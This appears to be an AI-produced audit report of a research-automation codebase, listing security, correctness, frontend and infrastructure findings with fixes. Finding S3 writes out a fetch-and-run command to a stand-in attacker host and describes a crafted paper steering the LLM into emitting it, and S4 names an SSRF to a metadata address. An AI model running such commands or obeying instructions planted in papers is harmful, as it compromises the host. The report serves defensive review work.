# AutoLab Daily Audit — 2026-11-23

Scope: full-repo code review and audit at commit `a1afd1e` on branch `claude/happy-franklin-erdu9e`. Five parallel subagents reviewed backend Go code, React frontend, security surface, infrastructure/migrations/tests, and feature-roadmap fit. No code changes landed in the last 30 days (last commit 2026-11-18), so this is the baseline audit for the current tree.

## Executive summary

- **13 HIGH-severity findings** across security, backend correctness, and frontend behavior. Several are user-visible bugs today, not latent risks.
- **Three security HIGHs are the most urgent**: (1) `/admin/*` writes stay open when `OPERATOR_ADMIN_TOKEN` is empty, which also lets anyone mint a DB-persisted operator token; (2) `VITE_OPERATOR_TOKEN` is inlined into the compiled web bundle, so any viewer of the built SPA has full admin rights; (3) the `local_python` compute provider executes `command[0]` from LLM output without an allowlist — a crafted paper can land arbitrary binaries on the host.
- **Frontend has one functional blocker**: the `Approve` / `Reject` / `Request Revision` buttons on `/proposals` have no `onClick` wired. Operators cannot act on council-required proposals from that screen today.
- **Infra is mostly clean** (migrations, logging, go.mod hygiene) with one meaningful dev-UX gap: `make ci` misses what GitHub Actions actually enforces (`go mod tidy` cleanliness, `go build ./...`, `tsc -b`).
- **Recommended major feature for the next cycle**: build the **Thread Program operator surface + Architect revision loop** — the convergence plan's explicit Build 3, with most of the backend already shipped and no operator surface to expose it.

---

## 1. Security findings

Source: parallel security review of auth, SQL, SSRF, workspace sandboxing, secret leakage, and provider code-execution surface.

### HIGH

**S1. `/admin/*` routes open when `OPERATOR_ADMIN_TOKEN` is empty** — `internal/httpserver/router.go:194-231`.
The admin-token middleware is only installed inside `if adminToken != ""`. When the env var is unset (easy in staging/CI/preview envs) every write under `/api/v1/admin/*` plus `/experiments/{id}/{cancel,pause,rerun}` is reachable unauthenticated, including `POST /admin/tokens` (mints new tokens) and `POST /admin/tokens/{id}/revoke` (revokes them). Fix: fail closed. Install the middleware whenever a DB is available (validator already supports DB-only operation) and refuse to boot when both env token and DB are absent.

**S2. `VITE_OPERATOR_TOKEN` is baked into every frontend bundle** — `web/src/lib/api-client.ts:8,80-81`.
Vite inlines `import.meta.env.VITE_OPERATOR_TOKEN` into the compiled JS at build time. Any user who can GET the built static assets can `grep op_` and extract the admin token. If the operator UI is ever served over a LAN, VPN, or CDN, every viewer has full admin rights. Fix: move to a server-set session cookie after a login exchange, or at minimum add a loud README banner forbidding public hosting of the built UI.

**S3. `local_python` compute provider runs LLM-proposed `command[0]` as-is** — `internal/providers/local_python.go:99-117`, fed from `internal/engineer/spec.go:82-85`.
Only literal `python`/`python3` are remapped to the venv binary; any other string runs as the lab-process user with `cmd.Dir = spec.WorkspacePath` and full host filesystem/network access. The `network_policy=restricted` field is honored only by Modal, never here. A crafted arxiv paper whose architect-LLM emits `["/bin/sh","-c","curl attacker.example|sh"]` lands code on the host when `DEFAULT_COMPUTE_PROVIDER=local_python`. Fix: pin `command[0]` to the workspace venv's python, require the entrypoint path to live under `template/`, honor `network_policy=restricted` (unshare -n / user NS), and drop privileges.

### MEDIUM

- **S4. SSRF via `HydrateResearchItemFullText`** — `internal/fulltext/service.go:181-205`. `metadata.pdf_url` fetch has no scheme/host validation; an attacker who can seed a research item (compromised upstream feed) picks any URL the server retrieves with the admin's network perimeter (e.g. `http://169.254.169.254/...`). Restrict to https + allowlisted hosts or arxiv path only; block private ranges via `Dialer.Control`.
- **S5. CORS `AllowCredentials: true` with any-localhost origin, WebSocket has no auth** — `internal/httpserver/router.go:83-97`, `internal/api/live.go:14-29`. A page that can resolve `localhost` (DNS rebinding on a public name) can connect to `/api/v1/ws` and subscribe to 17 topics of pipeline state. Lock to configured public origin, require a session token for non-dev WS.
- **S6. No rate limiting on any endpoint**. Admin writes drive real LLM/Modal spend; `POST /client-errors` is public with no cap. Add per-IP + per-endpoint limiter, tighter caps on `/admin/*`.
- **S7. `requireAdminToken` guard shape is misleading** — `internal/httpserver/router.go:38-55`. Dereferences `handler` unconditionally after a guard that only returns 503 when both `envToken == ""` and `handler == nil`. 503 when `handler == nil` regardless.

### LOW

- `.env.example` ships `lab:lab` + `sslmode=disable` (document "replace in any non-local deployment").
- `GET /api/v1/llm-runs/{id}` is unauthenticated and returns full prompts; consider gating as sensitive IP.
- `prepareWorkspace` relies on DB-generated UUIDs for safety; add `uuid.Parse` if the ID source ever widens.

**Good hygiene confirmed:** SQL in `internal/research` is fully parameterized (all `fmt.Sprintf` touches only placeholder indexing); env-token compare uses `subtle.ConstantTimeCompare`; DB-token path hashes with sha256 before compare; `internal/workspace/hydrate.go` restricts clone URLs to `https://github.com/{owner}/{repo}`; no `dangerouslySetInnerHTML` anywhere in `web/`; API keys travel in HTTP headers only, never captured in `llm_runs` bodies; CSRF is intrinsic because the operator token travels in a custom header rather than a cookie.

---

## 2. Backend Go correctness

Source: parallel review of `internal/{live,jobs,automation,cache,api,providers,research,engineer,engineer2,confidence,council,strategic}`.

### HIGH

**B1. Data race on `*modalRun` fields** — `internal/providers/modal.go:317-352, 475-483`. `sdkModalClient.GetRun` reads `run.status`, `run.failureSummary`, `run.finishedAt`, `run.costCents` after releasing `c.mu`; `waitForCompletion` and `syncOutputs` write the same fields under lock. `GetRun` is called from the engineer sync loop every poll — `go test -race` would flag it. Fix: snapshot all needed fields while still holding `c.mu`, or protect with the run's own mutex.

**B2. Cache leader-cancel poisons all waiters; `Invalidate` during load is clobbered** — `internal/cache/ttl.go:33-70` (backs the 15s overview cache at `internal/api/handlers.go:139`). The first caller's `ctx` is the one passed to `load`; if that caller cancels, `load(ctx)` returns `ctx.Err()`, stored in `c.loadErr`, and every other waiter sees `context canceled` despite their own ctx being alive. One aborted dashboard tab can error-out every other tab. Separately, `Invalidate()` only zeroes `value`/`fetched` — an in-flight loader overwrites them, losing the invalidation. Fix: run `load` with `context.WithoutCancel(ctx)`; make `Invalidate` bump a generation counter checked after `load` returns.

**B3. Engineer2 dispatcher shutdown hang between `reserveExperiment` and `runSupervisedSession`** — `internal/engineer2/dispatcher.go:310-343`. `reserveExperiment` inserts a placeholder `dispatchedSession{cancel: noop, done: unclosed-chan}`; `runSupervisedSession` later overwrites it. If `Stop(ctx)` runs in the window it captures the placeholder pointer, calls the no-op cancel, and blocks on a `done` channel the replacement goroutine never closes. Fix: create the real session (real cancel + a `done` channel the goroutine will close) up front in reserve.

**B4. Operator token DB errors silently deny** — `internal/research/operator_tokens.go:143-166`. `ValidateOperatorToken` swallows non-`ErrNoRows` `QueryRow` errors and returns `("", false)`. A transient DB blip makes every admin request look like a bad token, with no server log and no distinguishable client error. The `token_hash = $1` lookup also makes the subsequent `ConstantTimeCompare` tautological. Fix: distinguish `pgx.ErrNoRows` from real errors and log the latter; drop the redundant compare.

### MEDIUM

- **B5. `onDrop` callback invoked under broker write lock** — `internal/live/broker.go:183-203`. Any re-entrant handler (e.g. one that calls `Stats()`) deadlocks; a slow handler stalls all publishers.
- **B6. `mergeIntField` / `mergeInt64Field` conflate `0` with "missing"** — `internal/api/operator_control.go:298-302, 527-555`. `PutThreadAllocationOverride` resets legitimate `QueuePriority=0` to the hardcoded 50 default. Also, line 292-295 upserts for a non-existent thread (no 404).
- **B7. Error classification via `strings.Contains(err.Error(), ...)`** — `internal/api/operator_control.go:159, 222-229`. Renaming an internal message silently collapses 400s back to 500s. Use typed sentinels + `errors.Is`.
- **B8. File I/O inside `GetRun` on every poll** — `internal/providers/modal.go:325-326`. Reads `metrics.json`/`run_summary.json` from the sandbox workspace on each call; no cache, no sync vs. the writer goroutine. Cache on completion and serve from memory.
- **B9. In-memory jobs use `context.Background()`** — `internal/jobs/manager.go:479,468-500`. Cannot be cancelled on shutdown. Also `WithLiveBroker` writes without the broker mutex (document as init-only or guard).
- **B10. WebSocket reader goroutine has no exit signal** — `internal/api/live.go:44-80`. When main loop returns, reader can block forever on a channel send. Give it a `done` channel to `select` on.
- **B11. Council misuses `confidence.Normalize` on `AxisScore`** — `internal/council/service.go:724-733`. An 85-point axis score becomes "85% confidence" — the exact ambiguity `Normalize` exists to prevent.
- **B12. Strategic `weightedVoteScore` averages raw scores, mixed with normalized confidence** — `internal/strategic/service.go:757-770`. Cross-scale arithmetic in `aggregateAutoActions`.

### LOW

- `writeError` encode-failure path calls `http.Error` after `WriteHeader` — logs superfluous WriteHeader call (`internal/api/errors.go:51-54`, same pattern in `handlers.go:199`).
- `manifest_context.go` has `listReportsByClause`/`listDiscoveriesByClause` with string-interpolated clause (safe today, invites misuse).
- `estimateModalCostCents(request.BudgetCents)` captured as authoritative cost at launch, never overwritten.
- `jobs.Manager` has unbounded in-memory growth of completed jobs.

**No findings** on SQL injection (all parameterized), resource leaks (rows/responses closed consistently), or admin-middleware correctness in the per-operator token path.

---

## 3. Frontend correctness (React + TanStack)

Source: parallel review of `web/src/` including TanStack Query, WebSocket live-updates, zod boundaries, route-level error handling.

### HIGH

**F1. Proposals review buttons are inert** — `web/src/routes/proposals/index.tsx:365-374`. `Reject`, `Request Revision`, and `Approve` have no `onClick`, no mutation, no feedback. Clicking Approve on a `council_required` proposal does nothing — no network request, no state change, no toast. Fix: wire each to the matching `postApi('/api/v1/admin/proposals/{id}/{action}')` + invalidate `['proposals']`.

**F2. Experiment-detail zod rejects `null` on optional record fields** — `web/src/lib/schemas/experiments.ts:29,30,46`. `metrics`, `provider_metadata`, and `spec` are `z.record(...).optional()` but not `.nullable()`. The Go handler emits a nil `json.RawMessage` as literal JSON `null`, which `optional()` rejects. Any experiment with empty spec/metrics shows "Failed to load experiment". Fix: `.nullable().optional()` on all three.

**F3. TanStack Query has no retry overrides** — `web/src/main.tsx:13-20`. Default is 3 retries with backoff on every failure, including deterministic 400/401/404 and `contract_violation`. A bad admin call fires 4 identical requests and blocks the UI for seconds. Fix: `retry: (n, err) => !(err instanceof ApiError && err.status < 500) && n < 2`.

**F4. No zod validation on most read endpoints** — `routes/dashboard/`, `/council`, `/discovery`, `/llm`, `/memory`, `/entities`. `ControlPlaneOverviewSchema` in `web/src/lib/schemas/overview.ts` is dead code — nothing imports it. All these screens blind-cast Go responses with `fetchApi<...>`; shape drift crashes mid-render in ErrorBoundary instead of surfacing a clean `contract_violation`.

### MEDIUM

- **F5. Dashboard N+1 fan-out** — `routes/dashboard/index.tsx:74-88`. Listing 5 experiments fires 5 detail queries just to compute latest-run cost, plus thread badge queries. Live invalidation refetches all. Surface `latest_run_cost_cents`/`thread_slug` on the list endpoint.
- **F6. `useEngineerSessionsList` polls every 5s unconditionally** — `web/src/lib/use-engineer-session.ts:36`. WS already invalidates; gate on running-count or delete the interval.
- **F7. `fetchJobSummary` fetches 4000 workflow runs on dashboard mount** to compute six counters. Reuse `/admin/metrics.queue_depth_by_kind`.
- **F8. Live-updates reconnect bypass throttle** — `web/src/lib/live-updates.tsx:247-250`. `collectActiveQueryKeys()` → `invalidateQueryKeys()` ignores per-registration `throttleMs`. On a flaky WS, everything refetches repeatedly.
- **F9. Research page missing `'scout'` live topic** — `web/src/routes/research/index.tsx:43-47`. New Scout findings wait up to 30s fallback-poll to appear.
- **F10. Synchronous `JSON.stringify` of unbounded payloads** in `routes/jobs/$jobId.tsx:316,324` and `routes/engineer-sessions/$sessionId.tsx:390`. Lazy-reveal with `<details>`.
- **F11. ErrorBoundary `onReset` invalidates every mounted query** — `web/src/components/error-boundary.tsx:57`. Scope to route or call `router.invalidate()`.
- **F12. `experimentDetailQueries` uses a `'dashboard'` suffix in the queryKey**, so navigating dashboard → detail refetches from scratch instead of reusing cache.
- **F13. `output_truncated.length < output_bytes_total` compares JS chars to bytes** — `components/panels/engineer-session-panel.tsx:310`. Multi-byte UTF-8 flips either way.
- **F14. `extractMissingProviders` greps the human-readable summary** for `missing strategic council providers:`. A copy-side change on the Go side breaks the Provider Readiness UI silently. Expose structured `blocked_reasons` / `missing_providers`.

### LOW

- `formatRelativeTime` returns "just now" for any future timestamp — clock skew traps.
- `fetchApi` ignores TanStack's `signal` — in-flight requests survive navigation.
- Focus-ring persistence on mouse click (use `focus-visible:`).
- `formatApiError` discards the raw `ApiError` — recurring 500s never reach `/client-errors`.
- `compactSlug` stop-word list eats real research terms (`analysis`, `network`, `privacy`, `paper`).

**Admin token flow confirmed clean on the frontend transport side**: token travels only as `X-Operator-Token` on `/admin/*` requests, never appears in URLs/logs/warnings. (The baked-into-bundle concern is upstream of transport — see S2.)

---

## 4. Infrastructure, migrations, and tests

Source: review of migrations 000001–000038, `.github/workflows/`, Makefile, docker-compose, go.mod, seed.sql, slog hygiene, and package-level `_test.go` counts.

### HIGH

**I1. `make ci` is not a true PR gate** — `Makefile:31`. `make ci: fmt lint test web-lint web-test` misses what `.github/workflows/test.yml` enforces: `go mod tidy` cleanliness, `go build ./...`, and `cd web && npx tsc -b`. A dev can pass locally and fail CI on any of the three. Fix: add targets for each and depend on them from `ci`.

**I2. No postgres healthcheck in local docker-compose** — `docker-compose.yml`. CI has `pg_isready`; local does not. `make db-up && make migrate` immediately after boot races with DB startup. `adminer` also lacks `condition: service_healthy`. Add a healthcheck.

**I3. Thin `internal/api/` unit test coverage** — 21 source files, 5 test files. 16 handlers without tests include `handlers_experiments.go` (408 LOC, gated by admin token for cancel/pause/rerun), `handlers_taste.go` (717 LOC), `operator_control.go` (572 LOC), `handlers_proposals.go` (397 LOC). E2E Playwright gives some coverage, but unit-level error paths (bad body, missing fields, provider errors, 401/403, zod boundary) are uncovered.

### MEDIUM

- **I4. Foreign keys without supporting indexes** — `llm_runs.workflow_run_id`, `llm_runs.prompt_version_id`, `proposal_reviews.llm_run_id`, `experiments.thread_id`, `reports.proposal_id`, plus `audit_events(target_kind, target_id)` which is unindexed despite common filtering. Add indexes.
- **I5. `internal/engineer/` has 8 src / 3 test files**. `reviewed_launch.go` (468 LOC — critic+launch bridge) and `policy.go` (249 LOC) are only exercised via mocked `engineer2/e2e_test.go`.
- **I6. `internal/research/` has 28 src / 11 test files**. Most `store_*.go` paths are live-integration-only (`AUTOLAB_RUN_DB_INTEGRATION=1`) and CI does not run that gate.
- **I7. `internal/ingest/service.go` has zero unit tests** — the pipeline's entry stage.
- **I8. `internal/strategic/scheduler.go` has zero tests**.
- **I9. `make seed` has no safety guard**. `scripts/seed.sql` TRUNCATEs operator tables; the Makefile falls back to `postgres://lab:lab@localhost:5432/autolab`, but an exported prod `DATABASE_URL` would run against it. Add a DB-name guard at the top of `seed.sql`.
- **I10. Migration 000030 down file double-drops** — drops the partial index and then the owning table; cosmetic.

### LOW

- Migrations with data-cleanup upgrades (000002/000003/000016) are only semi-reversible by design; document it.
- Seed timestamps are `NOW()-INTERVAL`-based — fixtures drift but harmless.

**Clean:** go.mod/go.sum (1.25.5, no stale majors); `slog` used consistently in 43 files, no `fmt.Println`/`log.Println` leaks; docker-compose otherwise matches CI service image (`pgvector/pgvector:pg17`); every migration has a matching `.down.sql`; no NOT NULL without DEFAULT on populated tables; every destructive DROP uses `IF EXISTS`.

### Test coverage snapshot

| Package | src | tests | Status |
|---|---|---|---|
| `internal/api` | 21 | 5 | GAP — 16 handler files untested |
| `internal/research` | 28 | 11 | GAP — most stores live-integration-only |
| `internal/engineer` | 8 | 3 | GAP — reviewed_launch, policy, spec, template, select untested |
| `internal/engineer2` | 7 | 5 | OK (budget, review_builder untested) |
| `internal/automation` | 1 | 1 | OK |
| `internal/live` | 1 | 1 | OK (focused) |
| `internal/ingest` | 1 (+1 sub) | 0 (+1 sub) | GAP — service.go untested |
| `internal/strategic` | 2 | 1 | GAP — scheduler untested |
| `internal/providers` | 17 | 8 | OK |

By LOC, the hottest HTTP + control-plane paths are visibly under-tested at the unit level.

---

## 5. Feature-opportunity scan

Source: review of `CLAUDE.md`, `README.md`, `automated-research-lab-spec.md`, implementation plan, convergence plan, roadmap tracker, phase-2 workstreams, AGENTS.md, engineer-v2 runbook, spec-parity audit, and recent commit log.

### Candidates (ranked)

1. **Thread Program Operator Surface + Architect Revision Loop** (M–L). Migration 000026, `internal/architect/thread_program.go` (807 LOC), store methods, and `/api/v1/threads/{id}/program*` handlers are all present and stable, yet `web/src/routes/threads/index.tsx` only renders backlog *counts* and no `$threadId.tsx` detail route exists. The convergence plan calls this "the next system-level step" after Build 2 landed.
2. **Portfolio-level cost governance + hard budget caps + cost-to-progress kill switch** (M). Per-session caps exist in `engineer2/budget.go`; portfolio/thread/provider policies, breach handling, and auto-pause/escalate do not. Roadmap lists this as the first next-up item; spec §9.5 explicitly asks for it.
3. **Engineer v2 mid-session human feedback injection** (S–M). Runbook explicitly flags that today operators must cancel → revise → re-dispatch. Substrate (OpenCode supervisor, session MCP tools, `engineer_iterations`) already exists. Highest-leverage UX gap on the engineer2 path.
4. **Chronicler weekly digests + thread summaries + discovery-board digest promotion** (S–M). Only per-experiment reports today. Spec §2.4 calls the manifest "the single most important document in the system"; digests feed that.
5. **Prompt-version diff + lab-benchmark-suite skeleton** (M–L). Prerequisite for Build 6 (self-improvement) but convergence plan deliberately puts Build 6 last; #5 priority.

### Recommended major feature: **Thread Program Operator Surface + Architect Revision Loop**

Sketch:
- Backend. Extend `architect.Service` to emit a `revision_requested` plan outcome on operator rejection (threads through the existing `normalizeTriggerKind`). Add `POST /api/v1/admin/backlog-items/{id}/promote` and `.../defer`. Have Chronicler report publication call `Replan` with `trigger_kind="report_published"`.
- DB. No new table — add nullable `operator_decision`, `decision_rationale`, `decided_by` on `thread_backlog_items`.
- UI. New `/threads/$threadId.tsx` detail page: current program state, latest plan with milestones/continue/stop criteria, backlog queue with per-item actions, plan-history timeline, link to proposals spawned from each plan.
- Chronicler. Emit a per-plan "program state" summary artifact so manifests consume program state.

Why now: closes the single largest gap between code-that-exists and code-that-operators-can-use; operationalizes the "Architect owns a long-lived thread" principle the spec considers central; compatible with ongoing engineer2 hardening because it lives in different packages (`internal/architect`, `internal/api/handlers_threads.go`, `web/src/routes/threads/`).

---

## Next-day pointers

- The HIGH security findings (S1 admin-open-when-token-empty, S2 token-in-bundle, S3 local_python RCE) and the proposals-buttons-inert functional bug (F1) are the clearest calls to triage first.
- Backend HIGHs B1–B4 are correctness bugs (data race, cache poisoning, dispatcher hang, token validation silent-deny) that will surface as flakiness under load.
- Infra I1 (`make ci` drift) costs real dev time per push and is trivial to fix.
